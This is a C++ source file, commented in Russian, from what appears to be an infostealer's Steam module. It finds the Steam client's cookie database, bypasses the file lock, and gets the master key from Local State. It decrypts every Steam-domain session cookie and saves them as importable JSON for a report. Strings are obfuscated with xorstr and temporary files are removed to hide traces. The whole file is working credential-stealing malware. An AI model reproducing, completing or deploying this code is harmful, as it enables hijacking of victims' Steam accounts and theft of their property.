#include "messenger/steam_grabber.h"
#include <iostream>
#include <fstream>
#include <vector>
#include <filesystem>
#include <sstream>
#include <sqlite3.h>

// Подключаем зависимости проекта
#include "report.h"
#include "xorstr.h"
#include "utils/zc_utils.h"
#include "crypto/crypto_utils.h"
#include "browser/browser_utils.h" 

namespace fs = std::filesystem;

void SteamGrabber::grabAll(const std::string& basePath) {
    // 1. Определяем пути к Steam (но пока ничего не создаем)
    std::string localAppData = zc_utils::getEnvVar("LOCALAPPDATA");

    // Путь к Default (чаще всего здесь)
    std::string path_cookies = localAppData + xorstr("\\Steam\\htmlcache\\Default\\Network\\Cookies");
    std::string path_state = localAppData + xorstr("\\Steam\\htmlcache\\Default\\Local State");
    std::string path_state_alt = localAppData + xorstr("\\Steam\\htmlcache\\Local State");

    // Если нет в Default, проверяем корень htmlcache (старая структура)
    if (!fs::exists(path_cookies)) {
        path_cookies = localAppData + xorstr("\\Steam\\htmlcache\\Network\\Cookies");
        path_state = localAppData + xorstr("\\Steam\\htmlcache\\Local State");
    }

    // 2. Если файл куков существует, пробуем извлечь данные
    if (fs::exists(path_cookies)) {
        // Пытаемся найти ключ в одной из папок
        if (fs::exists(path_state)) {
            processSteamCookies(path_cookies, path_state, basePath);
        }
        else if (fs::exists(path_state_alt)) {
            processSteamCookies(path_cookies, path_state_alt, basePath);
        }
    }
}

void SteamGrabber::processSteamCookies(const std::string& cookiesPath, const std::string& localStatePath, const std::string& basePath) {
    // 1. Получаем Master Key
    std::vector<BYTE> masterKey = get_master_key_chromium(localStatePath);
    if (masterKey.empty()) return;

    // 2. Копируем базу (с обходом блокировки через Handle Stealing внутри browser_utils)
    std::string tempDbPath = copy_db_with_wal(cookiesPath);
    if (tempDbPath.empty()) return;

    // 3. Читаем SQLite из временной копии
    sqlite3* db;
    if (sqlite3_open(tempDbPath.c_str(), &db) == SQLITE_OK) {
        // Отключаем журналирование для скорости и чтобы не создавать лишние файлы
        sqlite3_exec(db, "PRAGMA journal_mode=OFF;", NULL, NULL, NULL);

        // Фильтруем только стимовские куки
        std::string query = xorstr("SELECT host_key, name, encrypted_value, path, is_secure, is_httponly, samesite, expires_utc FROM cookies WHERE host_key LIKE '%steam%'");
        sqlite3_stmt* stmt;

        if (sqlite3_prepare_v2(db, query.c_str(), -1, &stmt, NULL) == SQLITE_OK) {

            // Используем stringstream для буферизации JSON данных в памяти
            std::stringstream jsonBuffer;
            bool first = true;
            int cookieCount = 0;

            while (sqlite3_step(stmt) == SQLITE_ROW) {
                std::string host = (char*)sqlite3_column_text(stmt, 0);
                std::string name = (char*)sqlite3_column_text(stmt, 1);
                const void* blob = sqlite3_column_blob(stmt, 2);
                int len = sqlite3_column_bytes(stmt, 2);
                std::string path = (char*)sqlite3_column_text(stmt, 3);
                bool is_secure = sqlite3_column_int(stmt, 4);
                bool is_httponly = sqlite3_column_int(stmt, 5);
                int samesite_int = sqlite3_column_int(stmt, 6);
                long long expires_micro = sqlite3_column_int64(stmt, 7);

                std::vector<BYTE> encryptedValue((BYTE*)blob, (BYTE*)blob + len);
                std::string decryptedValue = "";

                if (!encryptedValue.empty()) {
                    decryptedValue = AESGCMDecrypt(encryptedValue, masterKey);
                }

                // Если не удалось расшифровать, пропускаем
                if (decryptedValue.empty()) continue;

                cookieCount++;

                std::string sameSite = xorstr("no_restriction");
                if (samesite_int == 1) sameSite = xorstr("lax");
                if (samesite_int == 2) sameSite = xorstr("strict");

                long long expires = 0;
                if (expires_micro != 0) {
                    expires = (expires_micro / 1000000) - 11644473600LL;
                    if (expires < 0) expires = 0;
                }

                std::string protocol = is_secure ? xorstr("https://") : xorstr("http://");
                std::string cleanHost = (host.size() > 0 && host[0] == '.') ? host.substr(1) : host;
                std::string url = protocol + cleanHost + path;

                if (!first) jsonBuffer << ",\n";
                first = false;

                jsonBuffer << "  {\n";
                jsonBuffer << "    \"url\": \"" << json_escape_std(url) << "\",\n";
                jsonBuffer << "    \"domain\": \"" << json_escape_std(host) << "\",\n";
                jsonBuffer << "    \"name\": \"" << json_escape_std(name) << "\",\n";
                jsonBuffer << "    \"value\": \"" << json_escape_std(decryptedValue) << "\",\n";
                jsonBuffer << "    \"path\": \"" << json_escape_std(path) << "\",\n";
                jsonBuffer << "    \"sameSite\": \"" << sameSite << "\",\n";
                jsonBuffer << "    \"secure\": " << (is_secure ? "true" : "false") << ",\n";
                jsonBuffer << "    \"httpOnly\": " << (is_httponly ? "true" : "false") << ",\n";
                jsonBuffer << "    \"hostOnly\": " << (host.size() > 0 && host[0] != '.' ? "true" : "false") << ",\n";

                if (expires == 0) jsonBuffer << "    \"session\": true\n";
                else {
                    jsonBuffer << "    \"session\": false,\n";
                    jsonBuffer << "    \"expirationDate\": " << expires << "\n";
                }
                jsonBuffer << "  }";
            }

            // 4. Если нашли валидные куки, ТОЛЬКО ТОГДА создаем папки и пишем файл
            if (cookieCount > 0) {
                std::string browserDir = basePath + xorstr("\\Browser");
                if (!fs::exists(browserDir)) fs::create_directory(browserDir);

                std::string steamOutputDir = browserDir + xorstr("\\Steam");
                if (!fs::exists(steamOutputDir)) fs::create_directory(steamOutputDir);

                std::ofstream jsonFile(steamOutputDir + xorstr("\\Cookies.json"));
                if (jsonFile.is_open()) {
                    jsonFile << "[\n" << jsonBuffer.str() << "\n]";
                    jsonFile.close();

                    ReportStats::addCookies(xorstr("Steam"), cookieCount);
                }
            }

            sqlite3_finalize(stmt);
        }
        sqlite3_close(db);
    }

    // 5. Удаляем временные файлы
    std::error_code ec;
    fs::remove(tempDbPath, ec);
    fs::remove(tempDbPath + xorstr("-wal"), ec);
    fs::remove(tempDbPath + xorstr("-shm"), ec);

    // Удаляем временную папку (родитель tempDbPath)
    fs::remove_all(fs::path(tempDbPath).parent_path(), ec);
}